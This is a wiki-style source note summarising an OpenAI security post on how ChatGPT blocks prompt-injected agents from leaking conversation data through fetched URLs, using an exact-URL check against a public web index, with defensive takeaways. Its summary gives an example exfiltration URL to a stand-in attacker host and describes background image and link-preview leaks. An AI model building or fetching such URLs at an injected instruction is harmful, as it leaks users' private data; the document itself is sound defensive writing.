---
title: "Keeping your data safe when an AI agent clicks a link"
type: source
created: 2026-12-16
updated: 2026-12-16
author: Adrian Spânu and Thomas Shadwell
date: 2026-01-28
source_url: https://openai.com/index/ai-agent-link-safety/
source_path: raw/openai-agent-link-safety.md
source_id: H11
publisher: OpenAI (Security)
evidence: docs
edition: ChatGPT URL fetch safeguards, January 2026
models: []
as_of:
status:
superseded_by: []
tags: [url-exfiltration, prompt-injection, chatgpt, safe-url, web-index]
---

# Keeping your data safe when an AI agent clicks a link

> OpenAI explains how ChatGPT blocks URL-based data exfiltration: it fetches a link automatically only if that exact URL is already public in an independent web index.

## Summary

A URL carries more than a destination. A prompt-injected model can request `https://attacker.example/collect?data=<private data>`, and the attacker reads the data from server logs. The request can happen in the background (an embedded image, a link preview), so the user may never see it.

OpenAI rejects a trusted-site allowlist as the main control, for two reasons. A link can start on a trusted domain and redirect to an attacker. And rigid allowlists cause frequent warnings that train people to click through. OpenAI says the target property is "this exact URL is safe to fetch automatically".

## Key points

- **Mechanism.** An independent web crawler records public URLs. It has no access to user conversations or accounts. Before an automatic fetch, the system checks whether the exact URL matches one the crawler saw.
- **Match:** the agent may load it automatically. **No match:** the agent is told to try another site, or the user must act behind a warning.
- **User warning** says the link is not verified, may include information from the conversation, and should be trusted before the user proceeds.
- **Scope of the guarantee.** The agent cannot quietly leak user-specific data through the URL itself. OpenAI does not guarantee that page content is trustworthy, that a site will not socially engineer the user, or that a page holds no harmful instructions.
- OpenAI treats this as one layer in defense in depth, with model-level mitigations, product controls, monitoring, and red teaming. It monitors for evasion. The post links a paper with full technical detail.

## Practical takeaways

- Block automatic requests to URLs that carry conversation data. Prefer a check on the exact URL, not on the domain.
- Check redirects at every hop, not only the first domain.
- If you build an agent that fetches pages, require user confirmation for URLs not seen on the public web.
- Block outbound image and link-preview loads that you cannot verify, because they leak data silently.

## Entities

[[openai]]

## Concepts

[[prompt-injection]], [[prompt-injection-defenses]], [[llm-application-security]]

## Notable claims & data

- OpenAI reports the design; no measured leak rates are given.
- The 2025-11-07 post [[openai-understanding-prompt-injections]] announced a coming report on detecting whether agent traffic would send conversation data. The raw capture of that post infers that this post is the report. The inference is not confirmed by either page.

## Connections

- Referenced by [[openai-designing-agents-resist-prompt-injection]] (Safe Url).
- Part of the same OpenAI defense set as [[openai-understanding-prompt-injections]] and [[openai-hardening-atlas-prompt-injection]].
- Anthropic's egress allowlist approach to the same risk: [[anthropic-securing-coding-agents-enterprise]].
